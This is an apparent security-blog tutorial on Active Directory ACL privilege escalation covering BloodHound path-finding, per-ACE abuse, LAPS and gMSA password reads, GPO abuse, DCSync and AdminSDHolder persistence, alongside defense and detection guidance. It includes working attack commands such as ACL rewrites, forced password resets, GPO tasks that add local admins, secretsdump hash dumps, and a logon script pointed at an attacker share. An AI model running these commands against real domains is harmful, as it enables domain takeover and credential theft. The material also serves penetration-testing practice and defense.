---
title: "Advanced AD — A Complete Guide to ACL Privilege Chains and DCSync"
description: "ACL-centric privilege escalation chains — per-object ACL abuse paths found with BloodHound CE, through LAPS, gMSA, GPO, DCSync, and AdminSDHolder, organized with conditions, commands, defense, and detection."
tags:
  - ActiveDirectory
  - BloodHound
  - ACL
  - DCSync
  - LAPS
  - gMSA
  - Hardening
  - OSCP
---

> [!warning] Practice only in authorized environments
> ACL attacks follow a flow of **actually changing an AD object's ACE and then restoring it**, so **if the work is interrupted midway, the production permission model is permanently distorted**. DCSync replicates away **every user's password hash**, which by itself is grounds for **replacing every password in the organization**. In environments that are not a lab, agree before starting the engagement on **"what you changed, when you will roll it back, and what the restore commands are"**, and record every ACE you changed and every credential you issued or extracted in your report.

> [!summary] ⏱️ 5-Second Key Summary
> - **One-line analogy**: An AD object's ACL is **"the approval line attached to every drawer"**. Even if you are not a domain admin, if **a single stamp reading "anyone may replace the key" is placed on one specific drawer**, the attacker swaps the "office key (password)" inside that drawer and drives away with it. DCSync corresponds to **"the right to replicate every key in the key vault"**.
> - **Core principle**: The attack is a combination of ① **per-object ACEs** (GenericAll, WriteDACL, WriteOwner, ForceChangePassword, AddKeyCredentialLink, etc.) and ② **the real power each ACE grants per object type** (User → password, Shadow Credentials; Group → adding members; Computer → RBCD, LAPS; GPO → code execution; Domain → DCSync). BloodHound computes this combination as **graph edges** and shows it as a single path.
> - **Easy to miss**: ① ACEs that arrive through **inheritance** (OU, AdminSDHolder). ② **Missed restoration** (ACE/password/membership). ③ **AdminSDHolder SDProp 60-minute cycle** — changes an attacker puts into a protected group are inherited as-is 60 minutes later. ④ New LAPS (2023) `msLAPS-Password` / `msLAPS-EncryptedPassword` **vs** legacy `ms-Mcs-AdmPwd`.
> - **Root measures**: **Tier model + sensitive ACL auditing (5136/4662) + Protected Users + AdminSDHolder monitoring + Just-in-Time (JIT) management + LAPS access separation + GPO change auditing**. "Least privilege" is not a direction but **an operational task that must be strictly re-reviewed every week**.

The [[Advanced AD - A Complete Guide to Kerberos Ticket Forgery and Delegation Attacks|Advanced AD — A Complete Guide to Kerberos Ticket Forgery and Delegation Attacks]] post covered attacks that hold the **key/ticket** itself, [[Advanced AD - Understanding and Defending Against Forced Authentication and Relay|Advanced AD — Understanding and Defending Against Forced Authentication and Relay]] covered the paths that **intercept authentication**, and [[Advanced AD - A Complete Guide to AD CS Certificate Attacks|Advanced AD — A Complete Guide to AD CS Certificate Attacks]] covered the **certificate issuance pipeline**. This post organizes **how to find, abuse, restore, and defend against the ACL write ACEs themselves that are the "preconditions" of all those chains**. For AD's basic structure (DACL, AdminSDHolder, SYSVOL), see [[AD Architecture Basics Before the Attack Chain - Kerberos, NTLM, DACL-ACE, GPO-SYSVOL and Domain Trusts|AD Architecture Basics Before the Attack Chain — Kerberos, NTLM, DACL/ACE, GPO/SYSVOL, and Domain Trusts]].

All commands are generalized with placeholders (`<domain>`, `<dc>`, `<user>`), the example domain is `corp.local`, and IPs are in the `10.0.0.0/24` private range. This PC cannot run a domain lab, so **the tool options and syntax were written against official READMEs and KBs, and the execution results themselves are unverified**. certipy, BloodHound CE, and impacket may differ in option names between versions, so **re-check with `-h`**. Reproduce them in the public labs in the "Lab environments" section.

---

## ACL attack summary at a glance

| Technique | Requirements | What you gain | Defense point to cut |
|---|---|---|---|
| **GenericAll (User)** | Full write on the victim User object | Password reset, Shadow Credentials, SPN addition | Protected groups, Protected Users, minimize ACEs |
| **GenericWrite (User)** | Write on victim User attributes | SPN addition (Targeted Kerberoast), logon script tampering | Separate the `servicePrincipalName` write ACE |
| **WriteDacl** | Modify the victim object's ACL itself | Add an arbitrary ACE → restart the chain | Audit ACL changes (event 5136) |
| **WriteOwner** | Change the victim object's owner | Gain WriteDACL as the owner | Owner Rights, auditing |
| **ForceChangePassword** | `User-Force-Change-Password` extended right | Reset **without knowing the previous password** | Audit password-reset ACLs, Protected Users |
| **AddSelf / AddMember (Group)** | Write the group's Member attribute or hold the Self-Membership extended right | Self-add to a privileged group | Protected groups (`adminCount=1`) |
| **AllExtendedRights** | Includes all extended rights | Everything: DCSync, ForceChangePassword, etc. | Separate Tier-0 ACEs |
| **WriteProperty (specific attribute)** | Per-attribute write ACE | Attribute-specific attacks (below) | Review ACEs per attribute |
| **AddKeyCredentialLink** | Write `msDS-KeyCredentialLink` | Shadow Credentials → PKINIT | Allow only the Key Admins group |
| **ReadLAPSPassword** | Read `ms-Mcs-AdmPwd` or `msLAPS-Password` | LAPS plaintext password | Minimize LAPS access ACEs |
| **ReadGMSAPassword** | Read `msDS-ManagedPassword` | gMSA's current NT hash | Minimize `msDS-GroupMSAMembership` |
| **GPO Modify** | GPC write + GPT SYSVOL write | Code execution on every host in the linked OU | Audit GPO changes, separate creation/linking |
| **DCSync** | `Replicating Directory Changes` + `...All` on the domain object | NT/krbtgt hashes of every account | Audit replication rights, monitor the original ACEs |

> [!important] Think of ACLs as "chains", not "numbers"
> A single `GenericAll` is effectively nothing on its own. What matters is **which object type the ACE is attached to**. GenericAll on a User means password, Shadow Credentials, and SPN entirely; GenericAll on a Computer means RBCD, LAPS, and Shadow Credentials; and GenericWrite on a GPO means **local SYSTEM on every host in the linked OU**. **What BloodHound does is exactly this: automatically compute the "effective privilege of each ACE per object type" and show it as a graph.**

---

## 1. BloodHound CE — from collection to path queries

### 1.1 Collection

**Windows side — SharpHound**:

```powershell
# Full collection as a domain user
.\SharpHound.exe -c All -d corp.local --zipfilename corp.zip

# Slimmed-down session collection (avoids local admin abuse)
.\SharpHound.exe -c Group,LocalGroup,Session,ACL,Trusts -d corp.local
```

**Linux side — bloodhound-python**:

```bash
bloodhound-python -u <user> -p '<pw>' -d corp.local \
  -ns 10.0.0.10 -c All --zip

# NTLM-disabled environment — Kerberos
bloodhound-python -u <user> -k -no-pass -d corp.local \
  -ns 10.0.0.10 -c All --zip
```

| `-c` collection | Meaning |
|---|---|
| `Group` | Group and member relationships |
| `LocalAdmin` / `LocalGroup` | Local admins and groups on each host |
| `Session` | Logon sessions — "which user is logged on to which host" |
| `ACL` | The core. All object ACEs |
| `Trusts` | Domain and forest trusts |
| `GPOLocalGroup` | Local group members set by GPO |
| `All` | All of the above |

**AD CS data** is generated separately with `certipy find -bloodhound` and uploaded together. For the detailed flow, see [[Advanced AD - A Complete Guide to AD CS Certificate Attacks|Advanced AD — A Complete Guide to AD CS Certificate Attacks]].

### 1.2 BloodHound CE structure

BloodHound CE (Community Edition) has a **Neo4j + web UI + REST API** structure. Uploaded collection results are stored in the graph, and you can explore arbitrary paths with **Cypher queries**. "Shortest Paths to Domain Admins" is the default query, but in practice **custom queries per user, per group, and per host** matter more.

### 1.3 Frequently used Cypher queries

```cypher
// 1) Current attacker → Domain Admins shortest path
MATCH p=shortestPath(
  (a:User {name:'ATTACKER@CORP.LOCAL'})-[*1..]->(g:Group {name:'DOMAIN ADMINS@CORP.LOCAL'})
)
RETURN p

// 2) Kerberoastable + attacker can reach via ACL
MATCH p=allShortestPaths(
  (a {name:'ATTACKER@CORP.LOCAL'})-[*1..]->(u:User {hasspn:true})
)
RETURN p LIMIT 25

// 3) Which User/Computer ACLs the attacker can change
MATCH p=(a {name:'ATTACKER@CORP.LOCAL'})-[:WriteDacl|WriteOwner|GenericAll|GenericWrite]->(t)
RETURN p LIMIT 50

// 4) Shadow Credentials targets
MATCH p=(a {name:'ATTACKER@CORP.LOCAL'})-[:AddKeyCredentialLink|GenericAll|GenericWrite|Owns]->(t)
RETURN p LIMIT 50

// 5) LAPS password readable
MATCH p=(a {name:'ATTACKER@CORP.LOCAL'})-[:ReadLAPSPassword]->(c:Computer)
RETURN p LIMIT 50

// 6) RBCD (AllowedToAct) edge
MATCH p=(a)-[:AddAllowedToAct]->(c:Computer)
WHERE a.name = 'ATTACKER@CORP.LOCAL'
RETURN p
```

> [!important] "A long path means safety" is not true
> BloodHound paths are **weighted by "the cost of the edges", not the number of edges**. Even if it is 10 steps, if each step is automated, **it finishes in one afternoon**. You must look at the number of attack paths together with "the number of attackers on the first edge".

- Sources: [SpecterOps — BloodHound CE official documentation](https://support.bloodhoundenterprise.io/), [BloodHound-Legacy README](https://github.com/BloodHoundAD/BloodHound), [SharpHound README](https://github.com/BloodHoundAD/SharpHound)

---

## 2. Abuse by ACE — what each write grants what

### 2.1 GenericAll

**Principle**: An ACL that contains every ACE. Full write on the object + all extended rights.
If the target is a User, everything from password reset to adding a KeyCredentialLink is possible.

**Command (example: password reset against a User)**:

```bash
# The target (victim) is the positional argument; the privileged account (attacker) is -altuser
# With an NT hash, use -althash instead of -altpass
impacket-changepasswd -reset corp.local/<victim>@<dc> \
  -newpass 'Pwn3dPassw0rd!' -altuser 'corp.local/<attacker>' -altpass '<pw>'

# Or net rpc
net rpc password '<victim>' 'Pwn3dPassw0rd!' -U '<attacker>%<pw>' -S <dc>
```

**Restore**: before ending the engagement, always reset to the original password (or a random long string if it is unavailable), and notify the password administrator beforehand. **Users in the Protected Users group may fail to reset** (policy-dependent).

### 2.2 GenericWrite

**Principle**: Writing attributes on the target object. Password reset is **not possible** (a separate extended right is required), but the variants below are.

**Targeted Kerberoast (adding an SPN)**:

```bash
impacket-targetedKerberoast.py -u <attacker>@corp.local -p '<pw>' \
  -d corp.local
# Or Rubeus (Windows)
.\Rubeus.exe kerberoast /user:<victim> /spn:dummy/host
```

**Logon script tampering** (writing the User object's `scriptPath`):

```powershell
Set-ADUser <victim> -ScriptPath '\\attacker\share\run.cmd'
```

### 2.3 WriteDacl

**Principle**: You can write the object's **ACL itself**. The attacker adds a `GenericAll` ACE to themselves and then restarts the chain.

**Command (impacket `dacledit.py`)**:

```bash
impacket-dacledit.py -action write \
  -rights FullControl -principal <attacker> \
  -target <victim> \
  corp.local/<attacker>:'<pw>' -dc-ip 10.0.0.10

# Restore after ending the attack
impacket-dacledit.py -action remove \
  -rights FullControl -principal <attacker> \
  -target <victim> \
  corp.local/<attacker>:'<pw>' -dc-ip 10.0.0.10
```

On older impacket versions without `dacledit.py`, use `ldapdomaindump` + a manual LDAP modify, or PowerView's `Add-DomainObjectAcl`.

### 2.4 WriteOwner

**Principle**: The right to change the owner. Since the owner implicitly holds WriteDACL,
the flow is **attacker → owner → WriteDACL → GenericAll → arbitrary attack**.

```bash
impacket-owneredit.py -action write -new-owner <attacker> \
  -target <victim> \
  corp.local/<attacker>:'<pw>' -dc-ip 10.0.0.10
```

If the Windows **"Owner Rights" SID** setting is not present in the ACL, the Owner automatically holds WriteDACL. When restoring, always restore to the **original owner**.

### 2.5 ForceChangePassword

**Principle**: The `User-Force-Change-Password` extended right (`00299570-246d-11d0-a768-00aa006e0529`). An ACE that lets you reset **without the previous password**. It is generally granted to the Help Desk group, but is often seen in environments where **"Account Operators"** is inappropriately delegated broadly.

**Command**: same as §2.1 (`impacket-changepasswd` or `net rpc password`).

### 2.6 AddSelf / AddMember (Group)

**Principle**: If you can write the group's `Member` attribute, or hold the `Self-Membership` extended right
(`bf9679c0-...`), you can add yourself to the group. Self-adding to a privileged group grants that group's permissions.

```bash
impacket-net -dc-ip 10.0.0.10 corp.local/<attacker>:'<pw>'@<dc> \
  group -name '<priv-group>' -join <attacker>
# impacket-net.py exists in the latest version. For older versions, use ldapmodify or PowerView.

# PowerView (Windows)
Add-DomainGroupMember -Identity 'Domain Admins' -Members '<attacker>'
```

**Restore is mandatory**:

```powershell
Remove-DomainGroupMember -Identity 'Domain Admins' -Members '<attacker>'
```

### 2.7 AllExtendedRights

**Principle**: Contains every extended right. On a User object it enables ForceChangePassword, on a Computer RBCD, on a Domain object DCSync, and so on — **different extended rights activate per object**.

### 2.8 WriteProperty (specific attribute) — dictionary of per-attribute dedicated attacks

| Attribute | Attack when written |
|---|---|
| `servicePrincipalName` | Targeted Kerberoast (§2.2) |
| `msDS-KeyCredentialLink` | Shadow Credentials (§3) |
| `msDS-AllowedToActOnBehalfOfOtherIdentity` | RBCD |
| `msDS-AllowedToDelegateTo` | Constrained Delegation |
| `userAccountControl` | Toggle `DONT_REQ_PREAUTH` → AS-REP Roast; toggle `TRUSTED_FOR_DELEGATION` → Unconstrained |
| `scriptPath` / `logonScript` | Logon script tampering |
| `profilePath` / `homeDirectory` | Collect Net-NTLMv2 via UNC access at logon |
| `altSecurityIdentities` | ESC14 (arbitrary certificate mapping) |

- Sources: [SpecterOps — Abusing Active Directory DACLs/ACEs](https://posts.specterops.io/an-ace-up-the-sleeve-designing-active-directory-dacl-backdoors-5c7fd3f7f38), [harmj0y — ACL attack dictionary](https://github.com/PowerShellMafia/PowerSploit/tree/dev/Recon), [impacket dacledit/owneredit](https://github.com/fortra/impacket)

---

## 3. Differences by object type — the same ACE works differently

### 3.1 User object

- **ForceChangePassword** → reset the password and immediately Kerberos logon
- **AddKeyCredentialLink** → Shadow Credentials → PKINIT → NT hash
  (see certipy shadow, [[Advanced AD - A Complete Guide to AD CS Certificate Attacks|Advanced AD — A Complete Guide to AD CS Certificate Attacks]] §4)
- **WriteSPN** → Targeted Kerberoast
- **WriteUAC** → `DONT_REQ_PREAUTH` → AS-REP Roast

### 3.2 Group object

- **AddMember / AddSelf** → gain group privileges
- **GenericWrite on Group** → can write `Member`
- **"Protected groups"** (Domain Admins, Account Operators, etc., `adminCount=1`)
  have their ACL restored by AdminSDHolder SDProp on a 60-minute cycle, so a persistent
  backdoor beyond simple member addition is difficult — but **the member addition itself holds for 60 minutes**,
  and other attacks can be completed in that window

### 3.3 Computer object

- **GenericAll** → RBCD (see §5.3 of the Kerberos post) + LAPS read + Shadow
  Credentials
- **AddAllowedToAct** → the RBCD-specific edge
- **WriteLAPSPassword** usually does not exist. The attack runs in the **ReadLAPSPassword**
  direction

### 3.4 GPO object

- **GenericWrite on GPO** → write GPT (SYSVOL) + modify GPC → local SYSTEM on **every host**
  in the linked OU (immediate scheduled task, logon script)
- SpecterOps' pyGPOAbuse / SharpGPOAbuse automate the **"add an immediate scheduled task →
  bump the GPO version number → the victim host picks it up at the next `gpupdate`"** flow

### 3.5 OU object

- **GenericAll on OU** → inherited write on every object under that OU (but each
  child object must allow inheritance)
- Modifying an OU's **GPO links** needs the Create/Delete-Link extended right — covered by
  GenericAll

### 3.6 Domain object — DCSync

- The combination of **`DS-Replication-Get-Changes`** (GUID `1131f6aa-9c07-11d1-f79f-00c04fc2dcd2`) + **`DS-Replication-Get-Changes-All`** (GUID
  `1131f6ad-...`) is the **DCSync qualification**
- Domain Admins, Enterprise Admins, and Domain Controllers hold these by default
- `AllExtendedRights` includes both, so an account holding AllExtendedRights on the Domain
  object can DCSync

### 3.7 AdminSDHolder

- The `CN=AdminSDHolder,CN=System,DC=corp,DC=local` object is the **"ACL template for
  protected groups"**. Every 60 minutes the SDProp thread force-inherits the template onto
  protected group members
- If an attacker adds an ACE favorable to themselves on AdminSDHolder, **within 60 minutes
  that ACE is applied to every Tier-0 user**
- The most dangerous "persistence point" from an operations standpoint

- Sources: [SpecterOps — edge explanations per object type](https://support.bloodhoundenterprise.io/hc/en-us/articles/14257537540507), [Microsoft — AdminSDHolder & SDProp](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/plan/security-best-practices/appendix-c--protected-accounts-and-groups-in-active-directory)

---

## 4. Reading LAPS passwords — legacy vs new LAPS

### 4.1 The two LAPS

| Product | Attributes | Introduced | Encryption |
|---|---|---|---|
| **Legacy LAPS** (Microsoft LAPS, separate install) | `ms-Mcs-AdmPwd`, `ms-Mcs-AdmPwdExpirationTime` | 2015+ | Stored in plaintext (protected by LDAP ACL) |
| **Windows LAPS** (built-in, 2023+) | `msLAPS-Password`, `msLAPS-EncryptedPassword`, `msLAPS-PasswordExpirationTime` | 2023 (includes Windows Server 2019/22, Windows 10/11 updates) | **DPAPI-NG encryption** possible (only the designated account or group can decrypt) |

**Organizations mid-migration have both attributes coexisting**, so attackers query both.

### 4.2 Enumeration

```bash
# ldapsearch - legacy LAPS
ldapsearch -x -H ldap://10.0.0.10 -D '<attacker>@corp.local' \
  -w '<pw>' -b 'DC=corp,DC=local' \
  '(ms-Mcs-AdmPwd=*)' ms-Mcs-AdmPwd sAMAccountName

# new LAPS
ldapsearch -x -H ldap://10.0.0.10 -D '<attacker>@corp.local' \
  -w '<pw>' -b 'DC=corp,DC=local' \
  '(|(msLAPS-Password=*)(msLAPS-EncryptedPassword=*))' \
  msLAPS-Password msLAPS-EncryptedPassword sAMAccountName
```

**impacket-based**:

```bash
# impacket (queries both the legacy ms-Mcs-AdmPwd and the new LAPS attributes)
impacket-GetLAPSPassword corp.local/<user>:'<pw>' -dc-ip 10.0.0.10

# new LAPS (Windows LAPS)
# NetExec (nxc) supports both formats
nxc ldap 10.0.0.10 -u <user> -p '<pw>' --laps
```

> [!note] 2023 LAPS encryption (`msLAPS-EncryptedPassword`)
> With Windows LAPS **password encryption** turned on, the password is
> stored in `msLAPS-EncryptedPassword` and **encrypted with DPAPI-NG**,
> so read permission alone does not yield the plaintext. Only the account or group designated by policy
> (`ADPasswordEncryptionPrincipal`; default: Domain Admins of that domain) can decrypt it,
> and it requires domain functional level Windows Server 2016 or later. With the new LAPS, the fact that **"even holding the read ACE
> it may not be plaintext"** is a major operational change.

### 4.3 After obtaining the password

Once you have the local administrator password, go straight to Pass-the-Password / wmiexec / smbexec:

```bash
impacket-wmiexec '<domain>/administrator:<laps-pw>@<target>'
# or Pass-the-Hash is possible (convert the LAPS password itself to an NT hash)
```

### 4.4 Defense

- Minimize the LAPS read ACE to the **"operator group that needs to look up local
  administrator passwords"**. A common mistake is **"Domain Users reading ms-Mcs-AdmPwd"**
  inherited across a whole OU
- Windows LAPS adds protection by enabling **password encryption**
- **Just-in-Time**: integrate with PAM (Privileged Access Management) and allow reads
  **only when needed**

### 4.5 Detection

- Audit access where the **`Property GUID`** of Event 4662 (DS Access) is the GUID of
  `ms-Mcs-AdmPwd` / `msLAPS-Password`
- Detect **sessions reading the LAPS attribute of an abnormally large number of hosts
  in a short time**

- Sources: [Microsoft — Windows LAPS overview](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-overview), [Microsoft — legacy LAPS](https://support.microsoft.com/en-us/topic/laps), [NetExec (nxc) README](https://github.com/Pennyw0rth/NetExec)

---

## 5. Extracting gMSA passwords

### 5.1 Principle

A Group Managed Service Account (gMSA) has the **DC automatically generate a complex
password, rotate it periodically**, and **store it as a BLOB in the `msDS-ManagedPassword`
attribute**. Only Principals registered in **`msDS-GroupMSAMembership`** can read that
BLOB. If an attacker belongs to that Principal, they decrypt the BLOB and obtain the
current NT hash.

### 5.2 Enumeration and extraction

```bash
# gMSADumper (Python)
python3 gMSADumper.py -u <user> -p '<pw>' -d corp.local

# NetExec
nxc ldap 10.0.0.10 -u <user> -p '<pw>' --gmsa
```

Example output (conceptual):

```
gMSA Account: svc_sql$
 NT Hash: aabbcc...
 Current Key: aes256=...
 Previous Key: aes256=... (valid during the rollover period)
```

### 5.3 Uses

With the NT hash you obtained:

- Request a Kerberos TGT (`impacket-getTGT -hashes :<NT>`)
- Issue a Silver Ticket (a gMSA is a service account, so it holds an SPN)
- Play the "account with an SPN" role in RBCD — use the gMSA itself in the S4U chain

### 5.4 Defense

- Include **only the hosts that genuinely need it** in `msDS-GroupMSAMembership`. Never
  make the mistake of putting a broad unit like Domain Computers into the group
- Also **forbid gMSAs from being members of high-privilege groups** — if a service
  account is Domain Admins, exposing the gMSA is exposing DA
- **Shorten the default 30-day rotation** (where possible)

### 5.5 Detection

- Access where the `Property GUID` of Event 4662 is `msDS-ManagedPassword`
- An abnormal Principal requesting a gMSA read → correlate account and host

- Sources: [Microsoft — Group Managed Service Accounts overview](https://learn.microsoft.com/en-us/windows-server/security/group-managed-service-accounts/group-managed-service-accounts-overview), [gMSADumper original](https://github.com/micahvandeusen/gMSADumper), [impacket README](https://github.com/fortra/impacket)

---

## 6. GPO abuse — code execution across the whole linked OU

### 6.1 Principle

A user with GPO modification rights changes two places: the **GPC (AD side)** and the
**GPT (SYSVOL side)**. If you insert **Scheduled Tasks Preferences**, **Immediate Task**,
**Startup/Logon Script**, or **Files/Registry Preferences**, they run automatically at the
**next `gpupdate` of every host under the OU the GPO is linked to**. Immediate Tasks fire
**immediately**.

### 6.2 Automation tools

**pyGPOAbuse (Linux)**:

```bash
python3 pygpoabuse.py corp.local/<user>:'<pw>' \
  -gpo-id '{31B2F340-016D-11D2-945F-00C04FB984F9}' \
  --command 'cmd /c net localgroup administrators <attacker> /add'
# Check the target GPO's GUID in "Group Policy Management", or
# search GenericWrite on GPO with BloodHound
```

**SharpGPOAbuse (Windows)**:

```powershell
.\SharpGPOAbuse.exe --AddComputerTask `
  --TaskName 'UpdateHelper' --Author 'CORP\admin' `
  --Command 'cmd.exe' `
  --Arguments '/c net localgroup administrators <attacker> /add' `
  --GPOName '<target-gpo>'
```

### 6.3 Always restore

A GPO attack leaves behind both **scheduled tasks and GPT files**. At the end:

1. Restore the original GPO version (back it up beforehand — mandatory)
2. Delete the files you added in the GPT directory
3. Restore the GPC's `versionNumber` and `gPCMachineExtensionNames`

**Restoration responsibility** lies with the attacker. If you forget, a task that **runs
repeatedly across the entire production environment** can be left behind.

### 6.4 Defense and detection

- **Separate GPO creation/modification rights**: keep the creation group (Group Policy
  Creator Owners) and the **link rights** (per OU) separate
- Audit **GPC changes** in Event **5136** (directory object change)
- **File creation/modification auditing** on the SYSVOL file server side (high IO cost,
  but worth it for Tier-0 protection)
- Microsoft Defender for Identity's "Suspicious GPO changes" alert

- Sources: [SpecterOps — Abusing GPO Permissions](https://posts.specterops.io/a-red-teamers-guide-to-gpos-and-ous-f0d03976a31e), [pyGPOAbuse original](https://github.com/Hackndo/pyGPOAbuse), [SharpGPOAbuse](https://github.com/FSecureLABS/SharpGPOAbuse)

---

## 7. DCSync — every password via replication rights

### 7.1 Principle

The replication protocol between Domain Controllers (**DRSUAPI** `IDL_DRSGetNCChanges`)
transfers a directory change set that includes **every user's credentials (NT/AES, krbtgt
included)**. Once an attacker becomes a Principal holding that replication right, they can
call DRSGetNCChanges like a **"fake DC"** and pull out every hash.

### 7.2 Conditions

- The attacker Principal holds the following **two extended rights** on the Domain object
  (or `AllExtendedRights`):
  - `DS-Replication-Get-Changes` (`1131f6aa-...`)
  - `DS-Replication-Get-Changes-All` (`1131f6ad-...`)
- **Generally held by Domain Admins / Enterprise Admins / Domain Controllers**. If the
  attacker **obtained these ACEs through an ACL attack**, it works even without DA
  membership

### 7.3 Commands

```bash
# dump hashes of every account
impacket-secretsdump corp.local/<attacker>:'<pw>'@dc01.corp.local

# only a specific user
impacket-secretsdump -just-dc-user administrator \
  corp.local/<attacker>:'<pw>'@dc01.corp.local

# krbtgt only (Golden Ticket material)
impacket-secretsdump -just-dc-user krbtgt \
  corp.local/<attacker>:'<pw>'@dc01.corp.local

# NTLM hashes only (excluding AES keys)
impacket-secretsdump -just-dc-ntlm corp.local/<attacker>:'<pw>'@dc01.corp.local

# Kerberos (NTLM-disabled environment)
export KRB5CCNAME=<attacker>.ccache
impacket-secretsdump -k -no-pass -dc-ip 10.0.0.10 \
  corp.local/<attacker>@dc01.corp.local
```

`-just-dc` / `-just-dc-user` / `-just-dc-ntlm` mix **remote NTDS.dit processing vs
replication calls**, and matter for minimizing attack traces and cutting time.

### 7.4 The "after DCSync" flow

- **krbtgt hash** → [[Advanced AD - A Complete Guide to Kerberos Ticket Forgery and Delegation Attacks|Golden Ticket]]
- **each machine account hash** → Silver Ticket
- **user hashes** → Pass-the-Hash, re-obtaining plaintext via offline cracking
- **Report side**: state explicitly that an engagement where DCSync was performed is a
  **target for a company-wide password reset**

### 7.5 Restoring traces

DCSync itself **only takes data out; it does not permanently change the ACL**. However:

- If the attacker **added an ACE on the Domain object to obtain that replication right**,
  you must **remove that ACE**
- For passwords **additionally reset during the attack** (accounts whose password you
  changed), notify the original owner of the reset
- After the engagement ends, formally request the operations team to do **two krbtgt
  resets** (24 hours apart) and **rotate every service account password**

### 7.6 Defense

- **Review every Principal** holding the Replicating Directory Changes/All extended rights.
  Microsoft's recommendation is "add no one beyond DA/EA/DC"
- If possible, isolate DCs into a **Tier-0 network segment**
- Microsoft Defender for Identity's "Suspicious replication requests" alert

### 7.7 Detection

- Event **4662**: `Access Mask = 0x100`, `Properties` includes the `DS-Replication-Get-Changes-All` GUID — normally a pattern that appears only between DCs.
  **An ordinary user/server requesting from a DC** is the DCSync signal
- On Windows 2016+ you need the subcategory under `Audit Directory Service Access`
  enabled

- Sources: [Microsoft — DRSUAPI replication rights](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-drsr/), [SpecterOps — DCSync detection](https://posts.specterops.io/mimikatz-dcsync-usage-exploitation-and-detection-1692d1b9faf5), [impacket secretsdump README](https://github.com/fortra/impacket/blob/master/examples/secretsdump.py)

---

## 8. AdminSDHolder · SDProp chain

### 8.1 Structure

- The **AdminSDHolder** object is the "ACL template" for protected groups (Domain Admins,
  Enterprise Admins, Account Operators, Backup Operators, etc., `adminCount=1`)
- The **SDProp** thread runs on the DC holding the PDC Emulator FSMO role on a **default
  60-minute cycle**, applying the template ACL to protected group members
- Even when a member leaves the group, `adminCount=1` and the ACL template inheritance
  remain (the "stale admin" phenomenon)

### 8.2 Attack

- If an attacker obtains **GenericAll** or **WriteDacl** on the AdminSDHolder object, they
  can make the Tier-0 ACL **inherit onto themselves automatically within 60 minutes**
- Even **without group membership**, they can secure permanent persistence via an ACE on a
  Tier-0 object

### 8.3 Defense and detection

- It is normal for only **Domain Admins · Enterprise Admins · System** to hold the ACL of
  AdminSDHolder itself
- Audit writes to `CN=AdminSDHolder` in Event **5136** (directory object change)
- Event **4780** ("The ACL was set on accounts which are members of administrators
  groups") — recorded when SDProp runs. An abnormal frequency is a change signal

- Sources: [Microsoft — AdminSDHolder & protected accounts](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/plan/security-best-practices/appendix-c--protected-accounts-and-groups-in-active-directory), [SpecterOps — AdminSDHolder Backdoor](https://posts.specterops.io/sneaky-active-directory-persistence-14-sidhistory-sneaky-beast-b7b07a9c9f0a)

---

## 9. Examples of attack flows on practice boxes

Nearly every real-world chain is visualized as a BloodHound path. Below is an example that
abbreviates only the path "skeleton", limited to public labs (machine flags, real
credentials, and detailed commands are omitted per the no-publication principle).

| Box | Path skeleton |
|---|---|
| **HTB Certified** | ordinary user → **WriteOwner on User** → set yourself as Owner → WriteDACL → **GenericAll on User** → that User belongs to a specific group → **Computer AddKeyCredentialLink via group membership** → Shadow Credentials → PKINIT → NT hash → AD CS chain |
| **HTB Cascade** | encrypted passwords in the legacy **Deleted Users attribute** via LDAP search → DPAPI decryption → group member → **LAPS read** → local admin → discovery of a **DCSync-capable account** |
| **HTB Blackfield** | AS-REP Roast → user plaintext → ForceChangePassword ACE → reset another user's password → LSA backup extraction → **DCSync** |
| **HTB Forest** | AS-REP Roast → user → `Exchange Windows Permissions` group member → **DCSync** (historical result of the WriteDACL inheritance added when Exchange 2007 was installed) |
| **HTB Return** | web application UI → **change the LDAP server setting to the attacker's LDAP** → collect plaintext credentials → service account → gMSA / LAPS chain |
| **HTB Support** | `UserInfo.exe` in an SMB share → hardcoded service account password → **GenericAll on Computer** → RBCD → machine admin |
| **HTB Monteverde** | Azure AD Sync service account password leak → **the Azure AD Connect service account holds DCSync rights** (granted automatically at install) → DCSync |

These paths are worth using as practice for **checking "the length and conditions of the
path" with BloodHound rather than "the attack itself"**. On the operations side, the key is
using the same BloodHound to check whether **your own paths** exist.

---

## 10. Common mistakes table

| Symptom | Cause | Response |
|---|---|---|
| `impacket-dacledit` returns "unsupported action" | old impacket version | reinstall impacket (latest fortra fork) or PowerView `Add-DomainObjectAcl` |
| `insufficient access rights` on `secretsdump` | no replication ACE, or `-just-dc-user` accessing an account that is not a DC | re-check the attacker → Domain node path with BloodHound |
| `KRB_AP_ERR_SKEW` | clock skew over 5 minutes | `ntpdate -q <dc>`; [[Advanced AD - A Complete Guide to Kerberos Ticket Forgery and Delegation Attacks|Advanced AD — A Complete Guide to Kerberos Ticket Forgery and Delegation Attacks]] §6.3 |
| `ms-Mcs-AdmPwd` looks empty in LDAP | no read ACE, or new LAPS migration | also query `msLAPS-Password` and `msLAPS-EncryptedPassword` together |
| `msDS-ManagedPassword` returns `NO_OBJECT` | not a gMSA account, or not a member of `msDS-GroupMSAMembership` | check the attacker → gMSA path with BloodHound, or check the member group |
| `changepasswd` returns "Access denied" | the target is Protected Users, or you only hold the `User-Change-Password` extended right without ForceChangePassword | re-check the ACE that includes the ForceChangePassword extended right |
| `dacledit`/`owneredit` returns success but it is not reflected in the BloodHound graph | BloodHound collection is cached | re-collect (running just `-c ACL` is fine) |
| you ran `gpupdate` after the attack but it is not reflected | version mismatch between the GPC `versionNumber` and the GPT `gpt.ini` | bump both, or re-run pyGPOAbuse |
| "Access denied" while restoring ACL tampering | **you lost ACL access yourself** through the tampering | re-authenticate as another Principal, prepare an "emergency restore account" in advance |

---

## 11. Defense — cut it off with operational design

### 11.1 Tier model

| Tier | Targets | Principle |
|---|---|---|
| **Tier 0** | DCs, PKI, identity infrastructure, Tier-0 admins | **Tier-0-only admin PCs and dedicated accounts**, no logon from other tiers |
| **Tier 1** | servers, backups, DBs | no logon with Tier-0 credentials |
| **Tier 2** | workstations | ordinary users — no Tier-0/1 credentials |

Microsoft's "Enhanced Security Admin Environment (ESAE, commonly Red Forest)" is officially
legacy, but **the Tier model itself remains valid in the 2024 guidance**. The modern
recommendation is **Enterprise Access Model + Privileged Access Workstation (PAW)**.

### 11.2 Sensitive-object ACL auditing

- Run these queries weekly with an automated script:
  - every Principal holding `DS-Replication-Get-Changes-All` on the Domain object
  - every Principal holding WriteDACL/GenericAll on AdminSDHolder
